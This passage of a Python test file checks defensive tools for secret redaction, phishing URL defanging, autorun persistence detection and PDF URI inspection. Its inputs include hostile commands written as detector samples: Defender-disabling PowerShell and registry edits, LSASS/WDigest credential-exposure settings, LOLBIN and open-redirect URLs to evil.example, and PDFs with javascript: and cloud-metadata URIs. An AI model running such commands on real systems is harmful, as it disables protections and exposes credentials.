    """Verify hyphenated Bearer nodeIDs, non-bearer check-up safety, defang_file fspath/TOCTOU, Defender tamper rules, and DNS pinning."""
    import os
    import socket
    import stat
    from types import SimpleNamespace
    import pytest

    phish = _load_script("02_phishing_link_defanger.py")
    port = _load_script("06_port_pulse_checker.py")
    auto = _load_script("08_autorun_persistence_guard.py")

    # 1. Hyphenated Bearer nodeIDs scrubbed while compound prose remains intact
    sample = (
        "node[foo-Bearer tokNode88] "
        "[203.0.113.55-Bearer tokSecret77] "
        "non-bearer header non-bearer check-up non-secret value post-token summary"
    )
    for fn in (phish._redact_secrets_and_ips, auto._sanitize_command):
        once = fn(sample)
        assert fn(once) == once
        for leak in ("tokNode88", "tokSecret77", "203.0.113.55"):
            assert leak not in once
        assert "node[foo-Bearer [REDACTED-SECRET]]" in once
        assert "[[REDACTED-IP]-Bearer [REDACTED-SECRET]]" in once
        for prose in ("non-bearer header", "non-bearer check-up", "non-secret value", "post-token summary"):
            assert prose in once

    # 2. Strict os.fspath fail-closed + TOCTOU (st_dev, st_ino) guard in defang_file
    for bad_obj in (None, 123, object(), "", "   ", "bad\x00urls"):
        assert phish._is_reparse_or_symlink(bad_obj) is True
        assert phish._has_reparse_ancestor(bad_obj) is True
        assert auto._is_reparse_or_symlink(bad_obj) is True
        assert auto._has_reparse_ancestor(bad_obj) is True
    with pytest.raises(ValueError):
        phish.defang_file(123)  # type: ignore[arg-type]

    urls_file = tmp_path / "toctou_urls.txt"
    urls_file.write_text("https://example.org/\n", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(
            os,
            "lstat",
            lambda _p: SimpleNamespace(
                st_mode=stat.S_IFREG | 0o600,
                st_file_attributes=0,
                st_size=18,
                st_dev=999999,
                st_ino=888888,
            ),
        )
        with pytest.raises(ValueError, match="TOCTOU"):
            phish.defang_file(urls_file)  # type: ignore[arg-type]

    # 3. Defender tamper rules (IOAVProtection, ArchiveScanning, registry) + sanitized StartupFolder Name
    assert "defender_or_shadow_tamper" in auto.flag_suspicious_autorun(
        "powershell Set-MpPreference -DisableIOAVProtection $true -DisableArchiveScanning $true"
    )
    assert "defender_or_shadow_tamper" in auto.flag_suspicious_autorun(
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableRealtimeMonitoring /d 1 /f'
    )
    startup_dir = tmp_path / "Startup"
    startup_dir.mkdir()
    (startup_dir / "helper-203.0.113.77-token=secretVal99.cmd").write_text("@echo off\n", encoding="utf-8")
    scanned = auto.scan_startup_folder(str(startup_dir))
    assert len(scanned) == 1
    assert "203.0.113.77" not in scanned[0]["Name"]
    assert "secretVal99" not in scanned[0]["Name"]
    assert "[REDACTED-IP]" in scanned[0]["Name"]

    # 4. 06_port_pulse_checker.validate_scan_target pins validated IP & rejects multi-record rebinding
    connect_hosts = []

    class _MockSock:
        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

    with monkeypatch.context() as mp:
        mp.setattr(
            port.socket,
            "getaddrinfo",
            lambda h, p, *a, **k: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))],
        )
        mp.setattr(
            port.socket,
            "create_connection",
            lambda addr, timeout=1.5: connect_hosts.append(addr[0]) or _MockSock(),
        )
        out = port.probe_ports_detailed("pinned.example.org", ports={80: "HTTP"}, timeout=0.2)
    assert out["open_count"] == 1
    assert connect_hosts == ["93.184.216.34"]

    with monkeypatch.context() as mp:
        mp.setattr(
            port.socket,
            "getaddrinfo",
            lambda h, p, *a, **k: [
                (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0)),
                (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("169.254.169.254", 0)),
            ],
        )
        with pytest.raises(ValueError, match="Blocked"):
            port.validate_scan_target("rebind-multi.example.org")


def test_cycle_468_non_secret_kv_lolbin_pdf_toctou_and_banner_sanitize(tmp_path: Path, monkeypatch) -> None:
    """Verify hyphenated KV preservation, Windows LOLBIN schemes, PDF lstat/fstat TOCTOU, and banner scrubbing."""
    import os
    import stat
    from types import SimpleNamespace
    import pytest

    phish = _load_script("02_phishing_link_defanger.py")
    pdf = _load_script("05_pdf_text_extractor_merger.py")
    port = _load_script("06_port_pulse_checker.py")
    auto = _load_script("08_autorun_persistence_guard.py")

    # 1. Non-secret hyphenated KV tokens stay intact across phish, auto, and port banner sanitizers
    sample = (
        "non-secret=keepme non-token=safe non-password=keep non-auth=ok "
        "api-key read-only mode "
        "node[foo-Bearer tokNode88] app-token=HyphenTok88 token=ApiKey SecretKey99 secret=RealPass12"
    )
    for fn in (phish._redact_secrets_and_ips, auto._sanitize_command, port._sanitize_banner_text):
        cleaned = fn(sample)
        assert fn(cleaned) == cleaned
        for kept in (
            "non-secret=keepme",
            "non-token=safe",
            "non-password=keep",
            "non-auth=ok",
            "api-key read-only mode",
        ):
            assert kept in cleaned
        for leak in ("tokNode88", "HyphenTok88", "SecretKey99", "RealPass12"):
            assert leak not in cleaned
        assert "node[foo-Bearer [REDACTED-SECRET]]" in cleaned
        assert "app-token=[REDACTED-SECRET]" in cleaned
        assert "token=ApiKey [REDACTED-SECRET]" in cleaned
        assert "secret=[REDACTED-SECRET]" in cleaned

    # 2. Modern LOLBIN URI schemes & Defender registry tampering coverage
    for bad_uri in (
        "ms-cxh://signin.example.test",
        "ms-cxh-full://setup",
        "powershell:whoami",
        "jscript:eval(1)",
        "smb://203.0.113.20/share/doc",
    ):
        res = phish.analyze_and_defang_url(bad_uri)
        assert res["risk_level"] == "SUSPICIOUS / HIGH"
        assert any("Dangerous non-HTTP execution scheme" in f for f in res["suspicious_flags"])
        assert "203.0.113.20" not in res["defanged"]

        bad_pdf = tmp_path / "lolbin.pdf"
        bad_pdf.write_bytes(
            b"%PDF-1.4\n1 0 obj << /Type /Page /URI (" + bad_uri.encode("ascii") + b") >> endobj\n%%EOF\n"
        )
        info = pdf.inspect_pdf_metadata(str(bad_pdf))
        assert "dangerous_uri" in info["risk_indicators"]

    assert "defender_or_shadow_tamper" in auto.flag_suspicious_autorun(
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableIOAVProtection /d 1 /f'
    )
    assert "lolbin_uri_or_reverse_shell" in auto.flag_suspicious_autorun("cmd /c start ms-cxh-full://payload")

    # 3. PDF non-regular (directory / FIFO) + lstat/fstat TOCTOU rejection
    sub_dir = tmp_path / "pdf_dir"
    sub_dir.mkdir()
    with pytest.raises(ValueError, match="non-regular"):
        pdf.extract_text_simple(str(sub_dir))
    with pytest.raises(ValueError, match="non-regular"):
        pdf.inspect_pdf_metadata(str(sub_dir))
    assert pdf.extract_text_simple(str(tmp_path / "missing.pdf")) == "File not found."

    real_pdf = tmp_path / "clean.pdf"
    real_pdf.write_bytes(b"%PDF-1.4\n1 0 obj<</Type/Page>>endobj\n%%EOF\n")
    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(
            os,
            "lstat",
            lambda _p: SimpleNamespace(
                st_mode=stat.S_IFIFO | 0o600,
                st_file_attributes=0,
                st_size=40,
            ),
        )
        with pytest.raises(ValueError, match="non-regular"):
            pdf.inspect_pdf_metadata(str(real_pdf))

    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(
            os,
            "lstat",
            lambda _p: SimpleNamespace(
                st_mode=stat.S_IFREG | 0o600,
                st_file_attributes=0,
                st_size=40,
                st_dev=123456,
                st_ino=654321,
            ),
        )
        with pytest.raises(ValueError, match="TOCTOU"):
            pdf.extract_text_simple(str(real_pdf))

    # 4. Port probe socket banner redacts secrets, user paths, and public IPs
    class _BannerSock:
        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def recv(self, _n):
            return rb"220 ready C:\Users\alice Authorization: Bearer tokBanner99 non-secret=keepme peer=203.0.113.88\r\n"

    fake_sock = _BannerSock()
    with monkeypatch.context() as mp:
        mp.setattr(port.socket, "create_connection", lambda addr, timeout=1.5: fake_sock)
        mp.setattr(port.select, "select", lambda r, w, x, t=0: ([fake_sock], [], []))
        res = port._probe_single_port("127.0.0.1", 8080, timeout=0.5, grab_banner=True)
    assert res["open"] is True
    assert "alice" not in res["banner"]
    assert "tokBanner99" not in res["banner"]
    assert "203.0.113.88" not in res["banner"]
    assert "[REDACTED-USER]" in res["banner"]
    assert "[REDACTED-SECRET]" in res["banner"]
    assert "[REDACTED-IP]" in res["banner"]
    assert "non-secret=keepme" in res["banner"]


def test_cycle_491_auth_kv_open_redirect_leetspeak_zxcv_and_hex_pdf_uri(tmp_path) -> None:
    """Verify auth= redaction parity, backslash/data open-redirects, zxcvbnm/leetspeak password checks, and PDF hex /URI detection."""
    phish = _load_script("02_phishing_link_defanger.py")
    port = _load_script("06_port_pulse_checker.py")
    pwd = _load_script("09_password_entropy_auditor.py")
    pdf = _load_script("05_pdf_text_extractor_merger.py")

    sample = (
        "non-secret=keepme non-token=safe non-password=keep non-auth=keep "
        "auth=AuthSecret99 app-token=HyphenTok88 helper-203.0.113.77-token=secretVal99"
    )
    for fn in (phish._redact_secrets_and_ips, port._sanitize_banner_text):
        cleaned = fn(sample)
        assert fn(cleaned) == cleaned
        for kept in ("non-secret=keepme", "non-token=safe", "non-password=keep", "non-auth=keep"):
            assert kept in cleaned
        for leak in ("AuthSecret99", "HyphenTok88", "secretVal99", "203.0.113.77"):
            assert leak not in cleaned
        assert "auth=[REDACTED-SECRET]" in cleaned
        assert "helper-[REDACTED-IP]-token=[REDACTED-SECRET]" in cleaned

    for trick_url in (
        r"https://example.org/login?next=\\evil.example/steal",
        "https://example.org/login?redirect=data:text/html,<script>alert(1)</script>",
        "https://example.org/login?return=ms-cxh://setup",
    ):
        res = phish.analyze_and_defang_url(trick_url)
        assert res["risk_level"] == "SUSPICIOUS / HIGH"
        assert any("Open-redirect" in f for f in res["suspicious_flags"]), trick_url

    leet_res = pwd.evaluate_password("P@ssw0rd2026!")
    assert "Contains common leaked/dictionary word" in leet_res["weak_patterns"]
    zxcv_res = pwd.evaluate_password("My!zxcv99Qp")
    assert any("zxcv" in w for w in zxcv_res["weak_patterns"])

    js_hex = b"javascript:app.alert(1)".hex().encode("ascii")
    imds_hex = b"http://169.254.169.254/latest/meta-data/".hex().encode("ascii")
    hex_pdf = tmp_path / "hex_uri.pdf"
    hex_pdf.write_bytes(
        b"%PDF-1.4\n1 0 obj<</Type/Action/S/URI/URI <" + js_hex + b">>>endobj\n"
        b"2 0 obj<</Type/Action/S/URI/URI <" + imds_hex + b">>>endobj\n%%EOF\n"
    )
    meta = pdf.inspect_pdf_metadata(str(hex_pdf))
    assert "dangerous_uri" in meta["risk_indicators"]
    assert "metadata_uri" in meta["risk_indicators"]
    assert meta["is_clean"] is False


def test_cycle_521_query_amp_autorun_rules_phish_officecmd_and_pdf_escaped_parens(tmp_path) -> None:
    phish = _load_script("02_phishing_link_defanger.py")
    pdf = _load_script("05_pdf_text_extractor_merger.py")
    port = _load_script("06_port_pulse_checker.py")
    autorun = _load_script("08_autorun_persistence_guard.py")

    # 1. URL query secret scrubbing preserves '&next=...' in port banner & autorun command sanitizers
    url_sample = "https://example.org/cb?token=secVal99&next=dashboard&non-auth=keep&auth=RealAuth77"
    for fn in (port._sanitize_banner_text, autorun._sanitize_command):
        scrubbed = fn(url_sample)
        assert "secVal99" not in scrubbed
        assert "RealAuth77" not in scrubbed
        assert "token=[REDACTED-SECRET]&next=dashboard&non-auth=keep&auth=[REDACTED-SECRET]" in scrubbed

    # 2. Autorun guard detects RunAsPPL=0, WDigest=1, PUAProtection/CFA tampering, Stop-Service WinDefend, ms-officecmd, hh.exe
    assert "lsass_or_credential_dump" in autorun.flag_suspicious_autorun(
        r"reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f"
    )
    assert "lsass_or_credential_dump" in autorun.flag_suspicious_autorun(
        r"reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f"
    )
    assert "defender_or_shadow_tamper" in autorun.flag_suspicious_autorun("Set-MpPreference -PUAProtection Disabled")
    assert "defender_or_shadow_tamper" in autorun.flag_suspicious_autorun("Stop-Service WinDefend -Force")
    assert "lolbin_uri_or_reverse_shell" in autorun.flag_suspicious_autorun("cmd /c start ms-officecmd:ofe|u|https://evil.example")
    assert "lolbin_uri_or_reverse_shell" in autorun.flag_suspicious_autorun("hh.exe https://evil.example/help.chm")
    # Hardening commands remain benign
    assert "lsass_or_credential_dump" not in autorun.flag_suspicious_autorun(
        r"reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 1 /f"
    )

    # 3. Phishing analyzer flags ms-officecmd: open redirects & PDF inspector decodes escaped parens in /URI (...)
    phish_res = phish.analyze_and_defang_url("https://example.org/login?next=ms-officecmd:ofe")
    assert phish_res["risk_level"] == "SUSPICIOUS / HIGH"
    assert any("Open-redirect" in f for f in phish_res["suspicious_flags"])

    escaped_pdf = tmp_path / "escaped_parens_uri.pdf"
    escaped_pdf.write_bytes(
        b"%PDF-1.4\n1 0 obj<</Type/Action/S/URI/URI (javascript:app.alert\\(1\\))>>endobj\n%%EOF\n"
    )
    pdf_meta = pdf.inspect_pdf_metadata(str(escaped_pdf))
    assert "dangerous_uri" in pdf_meta["risk_indicators"]








